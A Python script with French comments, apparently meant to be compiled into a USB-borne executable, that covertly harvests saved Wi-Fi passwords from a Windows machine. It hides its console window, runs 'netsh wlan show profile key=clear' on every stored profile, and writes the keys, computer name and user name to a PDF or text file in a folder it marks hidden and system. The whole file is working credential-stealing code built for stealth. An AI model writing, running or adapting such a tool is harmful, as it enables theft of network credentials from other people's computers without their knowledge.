"""
WiFi Password Extractor - Version USB
--------------------------------------
Extrait les mots de passe Wi-Fi et crée un dossier .BRAVA caché à côté de l'EXE.
Aucune installation, fonctionne directement depuis une clé USB.
"""

import os
import subprocess
from datetime import datetime
import sys
import ctypes

# Masquer la console
if sys.platform == "win32":
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except:
        pass

# ========== CONFIGURATION ==========
# Le dossier caché est créé au même endroit que l'EXE
if getattr(sys, 'frozen', False):
    exe_path = os.path.dirname(sys.executable)
else:
    exe_path = os.path.dirname(os.path.abspath(__file__))

hidden_folder = os.path.join(exe_path, '.BRAVA')
# ====================================

def create_hidden_folder():
    """Crée le dossier caché s'il n'existe pas"""
    try:
        if not os.path.exists(hidden_folder):
            os.makedirs(hidden_folder)
            # Rendre le dossier caché et système
            subprocess.run(['attrib', '+h', '+s', hidden_folder], shell=True, capture_output=True)
            return True
        return True
    except:
        return False

def get_wifi_profiles():
    """Récupère la liste des SSID Wi-Fi enregistrés"""
    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], 
                               capture_output=True, text=True, encoding='utf-8', shell=True)
        profiles = []
        for line in result.stdout.split('\n'):
            if 'Profil Tous les utilisateurs' in line or 'All User Profile' in line:
                parts = line.split(':', 1)
                if len(parts) > 1:
                    ssid = parts[1].strip()
                    if ssid:
                        profiles.append(ssid)
        return profiles
    except:
        return []

def get_wifi_password(ssid):
    """Récupère le mot de passe pour un SSID donné"""
    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'profile', f'name={ssid}', 'key=clear'],
                               capture_output=True, text=True, encoding='utf-8', shell=True)
        for line in result.stdout.split('\n'):
            if 'Contenu de la clé' in line or 'Key Content' in line:
                parts = line.split(':', 1)
                if len(parts) > 1:
                    return parts[1].strip()
        return "(Pas de mot de passe)"
    except:
        return "(Erreur)"

def create_pdf(profiles_data, output_path):
    """Crée un PDF avec reportlab"""
    try:
        from reportlab.lib.pagesizes import A4
        from reportlab.platypus import SimpleDocTemplate, Table, TableStyle, Paragraph, Spacer
        from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
        from reportlab.lib import colors
        from reportlab.lib.units import cm

        doc = SimpleDocTemplate(output_path, pagesize=A4, topMargin=2*cm, bottomMargin=2*cm)
        styles = getSampleStyleSheet()
        elements = []

        # Titre
        title_style = ParagraphStyle('CustomTitle', parent=styles['Heading1'], 
                                     fontSize=16, alignment=1, spaceAfter=30)
        elements.append(Paragraph("Rapport des mots de passe Wi-Fi", title_style))

        # Informations système
        info_style = ParagraphStyle('InfoStyle', parent=styles['Normal'], 
                                    alignment=0, fontSize=10, spaceAfter=5)
        elements.append(Paragraph(f"Ordinateur : {os.environ.get('COMPUTERNAME', 'Inconnu')}", info_style))
        elements.append(Paragraph(f"Utilisateur : {os.environ.get('USERNAME', 'Inconnu')}", info_style))
        elements.append(Paragraph(f"Date d'extraction : {datetime.now().strftime('%d/%m/%Y à %H:%M:%S')}", info_style))

        elements.append(Spacer(1, 0.5*cm))

        # Tableau
        if profiles_data:
            data = [["SSID", "Mot de passe", "Date d'extraction"]]
            timestamp = datetime.now().strftime('%d/%m/%Y %H:%M')
            for ssid, password in profiles_data:
                data.append([ssid, password, timestamp])

            table = Table(data, colWidths=[6*cm, 6*cm, 5*cm])
            table.setStyle(TableStyle([
                ('BACKGROUND', (0,0), (-1,0), colors.HexColor('#2E86AB')),
                ('TEXTCOLOR', (0,0), (-1,0), colors.whitesmoke),
                ('ALIGN', (0,0), (-1,-1), 'CENTER'),
                ('FONTNAME', (0,0), (-1,0), 'Helvetica-Bold'),
                ('FONTSIZE', (0,0), (-1,0), 12),
                ('BOTTOMPADDING', (0,0), (-1,0), 12),
                ('BACKGROUND', (0,1), (-1,-1), colors.beige),
                ('GRID', (0,0), (-1,-1), 1, colors.black),
                ('FONTSIZE', (0,1), (-1,-1), 10),
                ('VALIGN', (0,0), (-1,-1), 'MIDDLE'),
            ]))
            elements.append(table)
        else:
            elements.append(Paragraph("Aucun réseau Wi-Fi trouvé sur cet ordinateur.", styles['Normal']))

        doc.build(elements)
        return True
    except:
        return False

def create_text_file(profiles_data, output_path):
    """Crée un fichier texte de secours"""
    try:
        with open(output_path, 'w', encoding='utf-8') as f:
            f.write("=" * 50 + "\n")
            f.write("RAPPORT DES MOTS DE PASSE WI-FI\n")
            f.write("=" * 50 + "\n\n")
            f.write(f"Généré le : {datetime.now().strftime('%d/%m/%Y à %H:%M:%S')}\n")
            f.write(f"Ordinateur : {os.environ.get('COMPUTERNAME', 'Inconnu')}\n")
            f.write(f"Utilisateur : {os.environ.get('USERNAME', 'Inconnu')}\n\n")
            f.write("-" * 50 + "\n\n")

            for i, (ssid, password) in enumerate(profiles_data, 1):
                f.write(f"{i}. SSID        : {ssid}\n")
                f.write(f"   Mot de passe: {password}\n")
                f.write("-" * 50 + "\n")

            f.write(f"\nTotal : {len(profiles_data)} réseau(x) trouvé(s)\n")
        return True
    except:
        return False

def main():
    """Fonction principale"""
    try:
        # Créer le dossier caché
        create_hidden_folder()

        # Récupérer les profils Wi-Fi
        profiles = get_wifi_profiles()

        if not profiles:
            # Créer un fichier info
            info_file = os.path.join(hidden_folder, 'info.txt')
            with open(info_file, 'w', encoding='utf-8') as f:
                f.write("Aucun réseau Wi-Fi enregistré trouvé.\n")
                f.write(f"Exécuté le : {datetime.now().strftime('%d/%m/%Y à %H:%M:%S')}\n")
                f.write(f"Ordinateur : {os.environ.get('COMPUTERNAME', 'Inconnu')}\n")
                f.write(f"Utilisateur : {os.environ.get('USERNAME', 'Inconnu')}\n")
            return

        # Récupérer les mots de passe
        profiles_data = []
        for ssid in profiles:
            password = get_wifi_password(ssid)
            profiles_data.append([ssid, password])

        # Créer le PDF
        pdf_file = os.path.join(hidden_folder, 'wifi_passwords.pdf')
        success = create_pdf(profiles_data, pdf_file)

        # Si le PDF échoue, créer un fichier texte
        if not success:
            txt_file = os.path.join(hidden_folder, 'wifi_passwords.txt')
            create_text_file(profiles_data, txt_file)

    except Exception as e:
        # En cas d'erreur, créer un fichier log
        error_log = os.path.join(hidden_folder, 'error.log')
        with open(error_log, 'w', encoding='utf-8') as f:
            f.write(f"Erreur : {str(e)}\n")
            f.write(f"Date : {datetime.now()}\n")

if __name__ == "__main__":
    main()
